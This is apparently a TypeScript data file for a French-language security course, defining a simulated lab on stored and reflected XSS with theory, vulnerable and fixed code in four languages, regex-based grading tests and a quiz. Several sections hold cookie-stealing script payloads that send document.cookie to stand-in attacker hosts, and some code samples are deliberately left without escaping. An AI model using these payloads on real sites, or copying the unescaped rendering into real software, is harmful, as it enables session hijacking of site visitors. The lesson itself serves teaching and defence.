import type { LeconSeed } from "./types";

export const leconXss: LeconSeed = {
  slug: "xss-reflechi-stocke",
  title: "Cross-Site Scripting (XSS réfléchi & stocké)",
  category: "XSS",
  difficulty: "DEBUTANT",
  xpReward: 100,
  estimatedMinutes: 15,
  order: 2,
  summary:
    "Injectez un script malveillant dans les commentaires d'un blog tech, volez le cookie de session d'un lecteur, puis corrigez avec l'échappement HTML et une CSP.",
  content: {
    contexte:
      "Le blog « TechTribune » affiche les commentaires de ses lecteurs sans les filtrer. Chaque visiteur de l'article exécute donc aveuglément ce que les autres ont écrit. Vous devez démontrer la faille en injectant un faux script de vol de cookie — dans cet environnement 100 % simulé, rien ne sort du laboratoire.",
    mission:
      "Faites s'exécuter votre script dans la page du blog : injectez une balise <script> dans un commentaire pour simuler le vol du cookie de session d'un lecteur qui ouvre l'article.",
    simulation: {
      siteUrl: "https://blog.techtribune.local/article/42-securite-2025",
      siteTitre: "TechTribune — Article",
      siteDescription:
        "« Top 5 des bonnes pratiques sécurité en 2025 » — 3 min de lecture. Partagez votre avis en commentaire.",
      type: "commentaires",
      bouton: "Publier le commentaire",
      emplacement: {
        nom: "commentaire",
        label: "Votre commentaire",
        placeholder: "Écrivez votre commentaire…",
      },
      articles: [
        { titre: "", auteur: "Sophie (rédaction)", date: "il y a 2 h", texte: "Très bon article ! Le point 3 mérite un développement sur les en-têtes CSP." },
        { titre: "", auteur: "Mehdi", date: "il y a 1 h", texte: "Je partage : depuis que j'ai activé la validation côté serveur, plus de soucis sur mon site." },
      ],
      champValidation: "commentaire",
      patternsReussite: ["<\\s*script", "<\\s*img[^>]*onerror", "<\\s*svg[^>]*onload", "<\\s*iframe"],
      messageSucces: "Un lecteur ouvre l'article… son navigateur exécute votre script : cookie de session exfiltré !",
      donneesExtraites: [
        "document.cookie capturé : sessionid=8f3kx9-a2v7-techtribune-42",
        "Faux serveur exfiltrateur : POST https://pirate-eval.local/vol (démo : aucune donnée réelle)",
        "Session du lecteur « Sophie » désormais contrôlable par l'attaquant",
      ],
      devtools: {
        methode: "GET",
        url: "https://blog.techtribune.local/article/42 (rechargement du lecteur)",
        statutSucces: 200,
        corpsSucces:
          "<article>…</article>\n<section class=\"commentaires\">\n  <p>Votre commentaire RENDU SANS ÉCHAPPEMENT : <script>fetch('https://pirate-eval.local/vol?c='+document.cookie)</script></p>\n</section>",
        statutEchec: 200,
        corpsEchec:
          "<article>…</article>\n<section class=\"commentaires\">\n  <p>Votre commentaire échappé : &lt;script&gt;…affiché comme du texte inoffensif…&lt;/script&gt;</p>\n</section>",
      },
    },
    sousLeCapot: {
      titreMono: "Arbre DOM du navigateur du lecteur — après le rechargement",
      explication:
        "Le serveur stocke le commentaire brut puis le réinjecte dans le HTML. Le navigateur du lecteur ne peut pas deviner que ce contenu est hostile : il l'exécute comme s'il venait du site lui-même. C'est la conférence de confiance trahie : origine fiable + contenu contrôlé par un tiers = exécution de script.",
      lignes: [
        { texte: "// Rendu HTML du serveur pour le lecteur", type: "commentaire" },
        { texte: "<section class=\"commentaires\">", type: "normal" },
        { texte: "  <p>Très bon article ! Le point 3…</p>", type: "normal" },
        { texte: "  <p>&lt;script&gt;…&lt;/script&gt;  ← correct : échappé, inoffensif</p>", type: "normal" },
        { texte: "  <p><script>fetch('https://pirate-eval.local/vol?c='+document.cookie)</script>", type: "injecte" },
        { texte: "  ↑ injecté BRUT : le navigateur l'exécute</p>", type: "injecte" },
        { texte: "</section>", type: "normal" },
        { texte: "", type: "normal" },
        { texte: "→ fetch(document.cookie) envoyé à pirate-eval.local (simulation)", type: "resultat" },
      ],
    },
    theorie: {
      titre: "XSS : la faille la plus répandue du web",
      paragraphs: [
        "Le XSS (Cross-Site Scripting) consiste à glisser du JavaScript hostile dans une page vue par d'autres utilisateurs. « Réfléchi », il voyage dans la requête elle-même (paramètre d'URL affiché tel quel). « Stocké », il persiste en base — dans un commentaire, un profil, un message — et frappe chaque visiteur de la page.",
        "Avec un XSS, l'attaquant hérite de l'identité du site dans le navigateur de la victime : lecture du cookie de session, détournement de formulaires, frappe de touches, appels aux API internes avec les droits de la victime. Le SameSite et l'attribut HttpOnly du cookie réduisent la casse, mais ne remplacent pas le correctif : échapper le contenu à l'affichage.",
        "La défense en profondeur combine : échappement contextuel systématique à la sortie (HTML, attribut, JS, URL), assainissement à l'entrée pour le HTML légitime (par exemple DOMPurify côté serveur), et une Politique de Sécurité du Contenu (CSP) stricte qui interdit l'exécution de scripts inline et non listés.",
      ],
      impact: [
        "Vol de sessions en masse : chaque lecteur de la page contaminée peut être déconnecté de son compte réel et re-connecté à l'attaquant.",
        "Dépôt de chargeables persistants (miners, redirections vers du phishing) sur un site de confiance.",
        "Contournement du Same-Origin Policy : appels API avec les identifiants de la victime.",
        "Atteinte à la réputation et blocage par les navigateurs / Google Safe Browsing.",
      ],
      codes: [
        {
          langage: "nodejs",
          titreVulnere: "Vulnérable — commentaire réaffiché brut (Express)",
          codeVulnere:
            "app.get('/article/42', (req, res) => {\n  const commentaires = db.commentairesParArticle(42);\n  let html = '<section class=\"commentaires\">';\n  for (const c of commentaires) {\n    html += `<p>${c.auteur} : ${c.texte}</p>`; // texte injecté BRUT\n  }\n  html += '</section>';\n  res.send(html);\n});",
          titreSecurise: "Sécurisé — échappement HTML + CSP",
          codeSecurise:
            "import { escapeHtml } from './utils.js';\n\napp.get('/article/42', (req, res) => {\n  const commentaires = db.commentairesParArticle(42);\n  let html = '<section class=\"commentaires\">';\n  for (const c of commentaires) {\n    // Échappement à l'AFFICHAGE, même si les données semblent propres\n    html += `<p>${escapeHtml(c.auteur)} : ${escapeHtml(c.texte)}</p>`;\n  }\n  html += '</section>';\n  res.set('Content-Security-Policy',\n    \"default-src 'self'; script-src 'self'; object-src 'none'\");\n  res.set('X-Content-Type-Options', 'nosniff');\n  res.send(html);\n});",
        },
        {
          langage: "php",
          titreVulnere: "Vulnérable — echo sans htmlspecialchars",
          codeVulnere:
            "<?php\n$commentaires = $pdo->query('SELECT auteur, texte FROM commentaires WHERE article_id = 42')->fetchAll();\n?>\n<section class=\"commentaires\">\n<?php foreach ($commentaires as $c): ?>\n  <p><?= $c['auteur'] ?> : <?= $c['texte'] ?></p>\n<?php endforeach; ?>\n</section>",
          titreSecurise: "Sécurisé — htmlspecialchars avec ENT_QUOTES",
          codeSecurise:
            "<?php\n$commentaires = $pdo->query('SELECT auteur, texte FROM commentaires WHERE article_id = 42')->fetchAll();\nheader(\"Content-Security-Policy: default-src 'self'; script-src 'self'\");\n?>\n<section class=\"commentaires\">\n<?php foreach ($commentaires as $c): ?>\n  <p><?= htmlspecialchars($c['auteur'], ENT_QUOTES, 'UTF-8') ?>\n     : <?= htmlspecialchars($c['texte'], ENT_QUOTES, 'UTF-8') ?></p>\n<?php endforeach; ?>\n</section>",
        },
        {
          langage: "python",
          titreVulnere: "Vulnérable — Jinja2 avec |safe",
          codeVulnere:
            "@app.get('/article/42')\ndef article_42(request):\n    commentaires = Commentaire.objects.filter(article_id=42)\n    return render(request, 'article.html', {'commentaires': commentaires})\n\n# article.html — DANGEREUX : le filtre |safe désactive l'échappement\n# {% for c in commentaires %}\n#   <p>{{ c.auteur }} : {{ c.texte|safe }}</p>\n# {% endfor %}",
          titreSecurise: "Sécurisé — auto-échappement Jinja2 conservé",
          codeSecurise:
            "@app.get('/article/42')\ndef article_42(request):\n    commentaires = Commentaire.objects.filter(article_id=42)\n    return render(request, 'article.html', {'commentaires': commentaires})\n\n# article.html — l'auto-échappement de Jinja2 est actif par défaut\n# {% for c in commentaires %}\n#   <p>{{ c.auteur }} : {{ c.texte }}</p>\n# {% endfor %}\n\n# settings.py — durcissement CSP (django-csp)\n# CSP_DEFAULT_SRC = (\"'self'\",)\n# CSP_SCRIPT_SRC = (\"'self'\",)",
        },
        {
          langage: "java",
          titreVulnere: "Vulnérable — JSP avec out.println brut",
          codeVulnere:
            "<% // article.jsp — vulnérable\nfor (Commentaire c : commentaires) {\n    out.println(\"<p>\" + c.getAuteur() + \" : \" + c.getTexte() + \"</p>\");\n}\n%>",
          titreSecurise: "Sécurisé — échappement JSTL c:out",
          codeSecurise:
            "<%-- article.jsp — sécurisé : c:out échappe par défaut --%>\n<c:forEach var=\"c\" items=\"${commentaires}\">\n  <p><c:out value=\"${c.auteur}\" /> : <c:out value=\"${c.texte}\" /></p>\n</c:forEach>\n\n<%-- web.xml — en-tête CSP global via filtre --%>\n<filter>\n  <filter-name>CspFilter</filter-name>\n  <filter-class>com.techttribune.CspFilter</filter-class>\n</filter>",
        },
      ],
    },
    remediation: {
      explication:
        "Corrigez le rendu des commentaires dans l'éditeur : échappez le texte avant de l'injecter dans le HTML et ajoutez une CSP stricte. Les tests vérifient l'absence d'interpolation brute et la présence d'un échappement explicite.",
      codeVulnere: {
        nodejs:
          "app.get('/article/42', (req, res) => {\n  const commentaires = db.commentairesParArticle(42);\n  let html = '<section class=\"commentaires\">';\n  for (const c of commentaires) {\n    // TODO CORRIGE : interpolation brute = XSS stocké\n    html += `<p>${c.auteur} : ${c.texte}</p>`;\n  }\n  html += '</section>';\n  res.send(html);\n});",
        php:
          "<?php\n$commentaires = $pdo->query('SELECT auteur, texte FROM commentaires WHERE article_id = 42')->fetchAll();\n?>\n<section class=\"commentaires\">\n<?php foreach ($commentaires as $c): ?>\n  <!-- TODO CORRIGE : sortie brute = XSS stocké -->\n  <p><?= $c['auteur'] ?> : <?= $c['texte'] ?></p>\n<?php endforeach; ?>\n</section>",
        python:
          "@app.get('/article/42')\ndef article_42(request):\n    commentaires = Commentaire.objects.filter(article_id=42)\n    return render(request, 'article.html', {'commentaires': commentaires})\n\n# article.html — TODO CORRIGE : le filtre |safe désactive l'échappement\n# {% for c in commentaires %}\n#   <p>{{ c.auteur }} : {{ c.texte|safe }}</p>\n# {% endfor %}",
        java:
          "<% // article.jsp — TODO CORRIGE : sortie brute = XSS stocké\nfor (Commentaire c : commentaires) {\n    out.println(\"<p>\" + c.getAuteur() + \" : \" + c.getTexte() + \"</p>\");\n}\n%>",
      },
      codeSolution: {
        nodejs:
          "import { escapeHtml } from './utils.js';\n\napp.get('/article/42', (req, res) => {\n  const commentaires = db.commentairesParArticle(42);\n  let html = '<section class=\"commentaires\">';\n  for (const c of commentaires) {\n    html += `<p>${escapeHtml(c.auteur)} : ${escapeHtml(c.texte)}</p>`;\n  }\n  html += '</section>';\n  res.set('Content-Security-Policy', \"default-src 'self'; script-src 'self'; object-src 'none'\");\n  res.send(html);\n});",
        php:
          "<?php\n$commentaires = $pdo->query('SELECT auteur, texte FROM commentaires WHERE article_id = 42')->fetchAll();\nheader(\"Content-Security-Policy: default-src 'self'; script-src 'self'\");\n?>\n<section class=\"commentaires\">\n<?php foreach ($commentaires as $c): ?>\n  <p><?= htmlspecialchars($c['auteur'], ENT_QUOTES, 'UTF-8') ?>\n     : <?= htmlspecialchars($c['texte'], ENT_QUOTES, 'UTF-8') ?></p>\n<?php endforeach; ?>\n</section>",
        python:
          "@app.get('/article/42')\ndef article_42(request):\n    commentaires = Commentaire.objects.filter(article_id=42)\n    return render(request, 'article.html', {'commentaires': commentaires})\n\n# article.html — l'auto-échappement est conservé (pas de |safe)\n# {% for c in commentaires %}\n#   <p>{{ c.auteur }} : {{ c.texte }}</p>\n# {% endfor %}",
        java:
          "<%-- article.jsp — sécurisé avec JSTL --%>\n<c:forEach var=\"c\" items=\"${commentaires}\">\n  <p><c:out value=\"${c.auteur}\" /> : <c:out value=\"${c.texte}\" /></p>\n</c:forEach>",
      },
      tests: {
        nodejs: [
          { description: "Aucune interpolation brute des données dans le HTML", type: "interdit", pattern: "\\$\\{(c\\.texte|c\\.auteur|texte|commentaire)\\}" },
          { description: "Échappement HTML explicite avant l'affichage", type: "requis", pattern: "escapeHtml\\s*\\(|escape\\s*\\(|sanitize" },
          { description: "En-tête Content-Security-Policy défini", type: "requis", pattern: "Content-Security-Policy" },
        ],
        php: [
          { description: "Aucune sortie PHP brute des données", type: "interdit", pattern: "<\\?=\\s*\\$(c\\[|commentaire|texte)" },
          { description: "htmlspecialchars (ou équivalent) sur chaque affichage", type: "requis", pattern: "htmlspecialchars\\s*\\(|htmlentities\\s*\\(" },
          { description: "En-tête Content-Security-Policy défini", type: "requis", pattern: "Content-Security-Policy" },
        ],
        python: [
          { description: "Aucun filtre |safe (ou mark_safe) sur du contenu utilisateur", type: "interdit", pattern: "\\|\\s*safe|mark_safe\\s*\\(" },
          { description: "Échappement conservé (auto-échappement Jinja2 ou escape() explicite)", type: "requis", pattern: "\\{\\{\\s*c\\.(texte|auteur)\\s*\\}\\}|escape\\s*\\(|nl2br" },
        ],
        java: [
          { description: "Aucune concaténation brute dans out.println", type: "interdit", pattern: "println\\s*\\(\\s*\"<p>\"\\s*\\+\\s*(c\\.get|texte|commentaire)" },
          { description: "Échappement JSTL (c:out) ou OWASP Encoder", type: "requis", pattern: "c:out|Encode\\.forHtml|escapeHtml" },
        ],
      },
    },
    memo:
      "# Mémo — XSS (Cross-Site Scripting)\n\n## Familles\n- **Réfléchi** : la charge vient de la requête courante (paramètre URL, champ de recherche).\n- **Stocké** : la charge est persistée (commentaire, profil) et touche tous les visiteurs.\n- **DOM-based** : le JS client écrit `innerHTML` avec des données contrôlées.\n\n## Payloads de démonstration\n- `<script>alert(1)</script>`\n- `<img src=x onerror=alert(1)>`\n- `<svg onload=alert(1)>`\n- Vol de cookie : `fetch('https://attaquant.tld/vol?c='+document.cookie)`\n\n## Défense\n1. **Échappement contextuel à la sortie** : HTML (`&lt;`), attribut, JS, URL. Toujours à l'affichage.\n2. **Assainir le HTML légitime** côté serveur (DOMPurify / sanitize-html).\n3. **CSP stricte** : `script-src 'self'` sans `'unsafe-inline'`, `object-src 'none'`.\n4. **Cookies durcis** : `HttpOnly` (invisibles au JS), `Secure`, `SameSite=Lax/Strict`.\n5. **Framework moderne** : React/Vue/Angular échappent par défaut — n'utilisez jamais dangerouslySetInnerHTML sur du contenu utilisateur.\n\n## Réflexe Blue Team\n> Toute donnée utilisateur réaffichée sans échappement est une injection potentielle, même « connue » et « validée » à l'entrée.",
  },
  quiz: [
    {
      question: "Quelle est la différence entre XSS réfléchi et XSS stocké ?",
      options: [
        "Le réfléchi concerne les requêtes GET, le stocké les requêtes POST",
        "Le réfléchi voyage dans la requête courante ; le stocké est persisté en base et frappe chaque visiteur",
        "Le réfléchi s'exécute côté serveur, le stocké côté client",
        "Aucune différence, ce sont deux noms du même vecteur",
      ],
      correctIndex: 1,
      explanation:
        "Réfléchi : la charge transite par la requête (URL, champ) et n'atteint que ceux qui la déclenchent. Stocké : elle est enregistrée (commentaire, profil) et s'exécute pour tout visiteur de la page.",
    },
    {
      question: "Que permet un XSS à un attaquant ?",
      options: [
        "Uniquement modifier le texte affiché sur la page",
        "Exécuter du JavaScript avec l'identité du site dans le navigateur des victimes : voler sessions, clavier, appels API",
        "Lire directement les fichiers du serveur",
        "Déchiffrer les mots de passe stockés en base",
      ],
      correctIndex: 1,
      explanation:
        "Le script s'exécute dans l'origine du site de confiance : l'attaquant peut lire le DOM, les cookies accessibles (non HttpOnly), intercepter les saisies et appeler les API internes avec les droits de la victime.",
    },
    {
      question: "À quel moment faut-il échapper les données utilisateur ?",
      options: [
        "À l'entrée, avant stockage, une seule fois",
        "À la sortie, au moment de l'insertion dans le contexte cible (HTML, attribut, URL, JS)",
        "Jamais si le navigateur est à jour",
        "Uniquement sur les sites à fort trafic",
      ],
      correctIndex: 1,
      explanation:
        "L'échappement dépend du contexte de sortie, connu seulement au moment de l'affichage. Échapper à l'entrée casse les données légitimes et ne couvre pas tous les contextes de sortie.",
    },
    {
      question: "Que bloque une CSP « script-src 'self' » (sans unsafe-inline) ?",
      options: [
        "Tous les scripts externes y compris ceux du site",
        "Les scripts inline et ceux provenant d'autres origines que le site lui-même",
        "Rien, la CSP ne concerne que les images",
        "Uniquement les balises <iframe>",
      ],
      correctIndex: 1,
      explanation:
        "La CSP restreint les sources d'exécution de script. Sans 'unsafe-inline', les balises <script> inline — majoritaires dans les payloads XSS — ne s'exécutent plus.",
    },
    {
      question: "Pourquoi l'attribut HttpOnly sur les cookies de session ?",
      options: [
        "Il empêche l'envoi du cookie vers d'autres domaines",
        "Il rend le cookie inaccessible en lecture depuis JavaScript, réduisant le vol par XSS",
        "Il chiffre le cookie côté serveur",
        "Il force le renouvellement du cookie à chaque requête",
      ],
      correctIndex: 1,
      explanation:
        "HttpOnly masque le cookie à document.cookie et aux XMLHttpRequest. Le XSS reste dangereux (actions avec la session), mais le vol direct de session devient impossible — défense en profondeur.",
    },
  ],
};
